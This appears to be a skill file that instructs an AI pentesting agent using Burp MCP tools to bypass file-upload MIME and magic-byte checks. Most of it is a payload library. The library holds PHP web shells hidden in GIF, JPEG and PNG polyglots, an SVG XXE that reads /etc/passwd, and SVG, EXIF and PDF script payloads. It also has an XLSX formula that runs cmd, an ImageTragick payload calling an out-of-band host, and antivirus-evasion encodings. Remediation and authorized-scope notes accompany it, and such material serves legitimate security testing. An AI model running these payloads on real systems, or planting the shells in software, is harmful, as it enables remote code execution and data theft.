---
skill: mime-type-validation-bypass
name: MIME Type Validation Bypass Testing
version: 1.0.0
category: file
severity: high
owasp: [A04:2021]
cwe: [CWE-434, CWE-436]
tags: [vapt, file, upload, mime, magic-bytes, bypass]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, base64_encode]
inputs: [target, upload_endpoint, file_field]
outputs: [findings.json, poc/, evidence/]
---

# MIME Type Validation Bypass

## Purpose
Bypass MIME type validation — `Content-Type` header, magic bytes,
or content inspection — to upload files the server accepts but which
contain different (malicious) content.

## When to Use
- Upload rejects based on `Content-Type` header (`application/x-php`
  rejected, `image/jpeg` accepted).
- Upload rejects based on magic bytes (file signature).
- Upload rejects based on extension only — cross-ref `77`.
- ImageMagick / libvips / PDF / Office parsers in the pipeline.

## Preconditions & Signals
- Upload accepts `image/jpeg` but rejects `text/plain`.
- Upload accepts `.jpg` but rejects `.php`.
- Upload error mentions "invalid file type" — could be MIME or
  magic byte.
- Upload accepts `.jpg` with `Content-Type: image/jpeg`, rejects
  `.jpg` with `Content-Type: text/plain` → header check.

## Agent Workflow
1. **Classify the check**:
   - Send `.txt` with `Content-Type: image/jpeg` → accept?
     → header-based MIME check.
   - Send `.txt` with `Content-Type: text/plain` → reject?
     → header-based.
   - Send `.jpg` (magic bytes `FF D8 FF`) with malicious content →
     accept? → magic-byte check may pass.
2. **Header-only bypass**:
   - Set `Content-Type: image/jpeg` in the multipart part.
   - Body = PHP / HTML / SVG.
   - If accepted → MIME check bypassed.
3. **Magic-byte check bypass**:
   - Prepend valid magic bytes to payload.
   - GIF: `GIF89a` (47 49 46 38 39 61)
   - JPEG: `FF D8 FF E0` (JPEG/JFIF header)
   - PNG: `89 50 4E 47 0D 0A 1A 0A`
   - PDF: `%PDF-1.4`
   - ZIP: `50 4B 03 04`
   - WebP: `RIFF....WEBP`
   - BMP: `BM`
   - After magic bytes, append malicious content.
4. **Polyglot**:
   - GIF+PHP: `GIF89a<?php system($_GET['c']); ?>`
   - JPEG+PHP: `FF D8 FF E0 ... <?php system($_GET['c']); ?>`
   - PNG+PHP: PNG bytes + `<?php ...`
   - SVG+XXE: valid SVG with XXE DTD (SVG is XML — XML parser runs)
   - PDF+JS: valid PDF with `/OpenAction` JS
5. **Content-Type + magic-byte combo** — send valid JPEG header + PHP
   body, with `Content-Type: image/jpeg`.
6. **Multiple `Content-Type` values** — send `Content-Type: image/jpeg`
   in multipart part and `Content-Type: application/x-php` in body
   (some frameworks trust header, some trust body).
7. **Boundary manipulation** — misparse Content-Type by attacking
   multipart boundary.
8. **Content-Disposition injection** — inject `filename` with
   `\r\nContent-Type:` inside.
9. **MIME sniffing** — some servers use `finfo_*` (magic bytes) and
   ignore client `Content-Type`.
10. **AV / content inspection** — if scanner present, check if:
    - Polyglot passes (scanner sees image magic, executes PHP).
    - Encoded payloads pass (base64-encoded PHP in body).
    - Fragmented payloads (payload split across comments, or
      reconstructed via separate requests).
11. **Confirm** — file with malicious content accepted and executable
    (or rendered) server-side.
12. **Evidence** — raw multipart request + response, retrieval + exec
    proof.

## Payload Library

**Header spoofing — Content-Type**
```http
------x
Content-Disposition: form-data; name="file"; filename="evil.php"
Content-Type: image/jpeg

<?php system($_GET['c']); ?>
------x--
```
(Server sees: `image/jpeg` → accept. Stored as `.php` → RCE if
executable.)

**Header spoofing — Content-Type with allowed extension**
```http
------x
Content-Disposition: form-data; name="file"; filename="evil.jpg"
Content-Type: image/jpeg

<?php system($_GET['c']); ?>
------x--
```

**Magic bytes — GIF**
```
GIF89a
<?php system($_GET['c']); ?>
```
(Raw bytes: `47 49 46 38 39 61 3c 3f 70 68 70 ...`)

**Magic bytes — JPEG**
```
FF D8 FF E0 00 10 4A 46 49 46 00 01 ... (JPEG header)
<?php system($_GET['c']); ?>
```

**Magic bytes — PNG**
```
89 50 4E 47 0D 0A 1A 0A ... (PNG header)
<?php system($_GET['c']); ?>
```

**Magic bytes — PDF**
```
%PDF-1.4
1 0 obj
<< /OpenAction << /S /JavaScript /JS (app.alert('xss')) >> >>
endobj
xref
...
%%EOF
```

**Magic bytes — ZIP (for zip slip, cross-ref `86`)**
```
PK\x03\x04 (ZIP header)
... zip structure with traversal filenames
```

**Magic bytes — WebP**
```
RIFF....WEBP ... 
```

**Polyglot — GIF+PHP (most reliable)**
```
GIF89a
<?php
system($_GET['c']);
?>
```
(This is a valid GIF *and* a valid PHP file. Image viewer displays a
1×1 GIF; PHP interpreter executes the `<?php ?>` block.)

**Polyglot — JPEG+PHP**
```
\xFF\xD8\xFF\xE0\x00\x10\x4A\x46\x49\x46\x00\x01\x01\x00\x00\x01
\x00\x01\x00\x00\xFF\xDB\x00\x43\x00... (valid JPEG)
<?php system($_GET['c']); ?>
\xFF\xD9
```
(JPEG EOI before PHP — image shows, PHP executes after.)

**Polyglot — PNG+PHP**
```
\x89\x50\x4E\x47\x0D\x0A\x1A\x0A
... PNG data ...
<?php system($_GET['c']); ?>
```
(Place PHP after IEND or in a tEXt chunk.)

**SVG + XXE (no magic bytes needed, SVG is XML)**
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text>&xxe;</text>
</svg>
```
(Content-Type `image/svg+xml` — passes MIME check, XXE fires on parse.)

**SVG + XSS**
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <script>alert(document.domain)</script>
</svg>
```

**PDF + JS (CVE-style)**
```
%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>
endobj
4 0 obj
<< /Type /Action /S /JavaScript /JS (app.alert(1)) >>
endobj
xref
0 5
trailer
<< /Root 1 0 R /Size 5 >>
startxref
...
%%EOF
```

**XLSX with formula + valid ZIP**
```
ZIP structure:
  [Content_Types].xml
  _rels/.rels
  xl/workbook.xml
  xl/worksheets/sheet1.xml  (contains <f>cmd|' /C calc'!A0</f>)
```
(Valid XLSX — magic bytes `PK`, MIME `application/vnd.openxmlformats-officedocument.spreadsheetml.sheet`.)

**DOCX with XXE**
```
ZIP containing:
  [Content_Types].xml
  _rels/.rels
  word/document.xml  (contains XXE DTD)
```
(Content-Type `application/vnd.openxmlformats-officedocument.wordprocessingml.document`.)

**ImageTragick (ImageMagick)**
```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://COLLAB/payload)'
pop graphic-context
```
(Name it `.jpg` or `.mvg`; magic check might be bypassed because
ImageMagick processes MVG.)

**EXIF payload**
```bash
exiftool -Artist="<script>alert(1)</script>" -Comment="<svg onload=alert(1)>" image.jpg
```
(File is valid JPEG; EXIF contains XSS. Some apps render EXIF in HTML.)

**Double Content-Type (multipart + body)**
```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=x

--x
Content-Disposition: form-data; name="file"; filename="evil.jpg"
Content-Type: image/jpeg

JPEG_MAGIC
<?php system($_GET['c']); ?>
--x--
```

**Content-Disposition injection**
```http
--x
Content-Disposition: form-data; name="file"; filename="evil.jpg"; Content-Type="image/jpeg"
Content-Type: text/plain

evil content
--x--
```
(Server may parse inner Content-Type from filename — messy.)

**Multipart boundary pollution**
```http
--x
Content-Disposition: form-data; name="file"; filename="evil.jpg"
Content-Type: image/jpeg

GIF89a<?php ...
--x--
```

**Base64 body (for AV evasion)**
```http
--x
Content-Disposition: form-data; name="file"; filename="evil.jpg"
Content-Type: image/jpeg

<?php system(base64_decode('c3lzdGVtKCRfR0VUWyJjIl0pOw==')); ?>
--x--
```
(Some AV scans for literal `system(`; base64 avoids that.)

**Chunked / fragmented payload**
```
Split PHP payload into multiple comment blocks:
<?php /*a*/ sy /*b*/ stem($_GET['c']); ?>
```
(AV regex misses; PHP concatenates.)

**UTF-8 BOM prepend (hides PHP from some scanners)**
```
\xEF\xBB\xBF<?php system($_GET['c']); ?>
```

**Null-byte in Content-Type**
```http
Content-Type: image/jpeg%00; charset=utf-8
```

**Case mismatch in Content-Type**
```http
Content-Type: IMAGE/JPEG
Content-Type: image/JPG
Content-Type: Image/Jpeg
```

**Non-standard Content-Type**
```http
Content-Type: image/jpeg
Content-Type: image/jpg
Content-Type: image/pjpeg
Content-Type: image/jpe
```

**Params on Content-Type**
```http
Content-Type: image/jpeg; charset=image/jpeg
```

**Testing magic-byte strictness**
```
1. Send bytes: FF D8 FF (JPEG magic only, no full JPEG)
   - If accepted → weak magic check (only first 3 bytes).
2. Send bytes: GIF89a (GIF magic only)
   - If accepted → weak magic check.
3. Send bytes: 89 50 4E 47 (PNG magic only)
   - If accepted → weak magic check.
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `Content-Type: image/jpeg` + PHP body accepted | Header MIME bypass |
| `GIF89a` + PHP body accepted | Magic-byte bypass |
| SVG+XXE accepted, XXE fires | Content-side bypass |
| PDF+JS accepted, JS executes | PDF bypass |
| XLSX+formula accepted | Formula injection |
| ImageMagick payload triggers OOB | ImageTragick |
| EXIF XSS accepted + rendered | EXIF XSS |

## False Positives
- File accepted but stored outside webroot.
- File accepted but re-encoded (JPEG recompressed — PHP stripped).
- File accepted but served with `Content-Disposition: attachment`.
- AV blocks payload (report as defense-in-depth working).
- WAF blocks.
- Server renames file with safe extension.

## Burp MCP Hooks
- `set_active_editor_contents` — required to embed binary content
  (magic bytes). Use raw editor mode.
- `send_http1_request` for each variant.
- `base64_encode` for base64 payloads.
- `get_proxy_history` to compare accept/reject.

## Reporting
Endpoint, bypass technique (header / magic / polyglot / content),
payload (raw bytes / hex dump), retrieval + exec proof, impact (RCE /
XXE / stored XSS), CVSS.

## Remediation
- Validate magic bytes (not just header).
- Validate full file structure (parse the file).
- Re-encode images (strip metadata, recompress).
- Content inspection (AV, sandbox).
- Allowlist exact MIME types.
- Do not trust `Content-Type` header — check actual content.
- Reject SVG if not needed; if needed, sanitise (no `<script>`,
  no DTD, no external entities).
- Reject PDFs with JS.
- Do not process untrusted files with vulnerable libraries
  (patch ImageMagick, libvips, PDF parsers).
- Store outside webroot.
- Serve with `Content-Disposition: attachment`.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Use harmless proof.
- Do not upload real malware.
- Do not leave test files; clean up.
- Log every request.

## References
- OWASP: "File Upload Cheat Sheet"
- CWE-434 / CWE-436
- ImageTragick
- PortSwigger: "File upload vulnerabilities"

## Card

```markdown
---
skill: mime-type-validation-bypass
card: true
full: full/78-mime-type-validation-bypass.md
severity: high
---
# MIME Type Validation Bypass — Card

## Purpose
Bypass MIME / magic-byte checks to upload content the server accepts
but which contains malicious payloads.

## Load when
- Upload accepts `image/jpeg` but rejects `text/plain`
- Need to test magic-byte validation
- Image / PDF / SVG / Office uploads

## Signals
- Rejects by `Content-Type` header → header check
- Rejects by file signature → magic check
- Rejects SVG but accepts PNG → content check

## Top payloads
| Goal | Payload |
|---|---|
| Header bypass | `Content-Type: image/jpeg` + PHP body |
| GIF+PHP | `GIF89a<?php system($_GET['c']); ?>` |
| JPEG+PHP | `FF D8 FF E0 ... <?php ... ?>` |
| SVG XSS | `<svg onload=alert(1)>` |
| SVG XXE | `<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]>` |
| PDF JS | `%PDF-1.4 ... /OpenAction << /S /JavaScript /JS (app.alert(1)) >>` |
| AV evasion | `<?php system(base64_decode('...')); ?>` |

## MCP tools
`set_active_editor_contents` (binary), `send_http1_request`,
`base64_encode`, `send_burp_collaborator` (XXE/ImageTragick OOB).

## Confirmed when
- Payload uploaded + executed (RCE / XSS / XXE)
- OOB callback received

## Load full skill for
- Full polyglot list
- ImageTragick specific
- XLSX/DOCX with formulas/XXE
- AV evasion techniques

## Cross-refs
- Extension bypass → `77` · Unrestricted upload → `75`
- XXE → `01` · XSS → `10`/`11`
```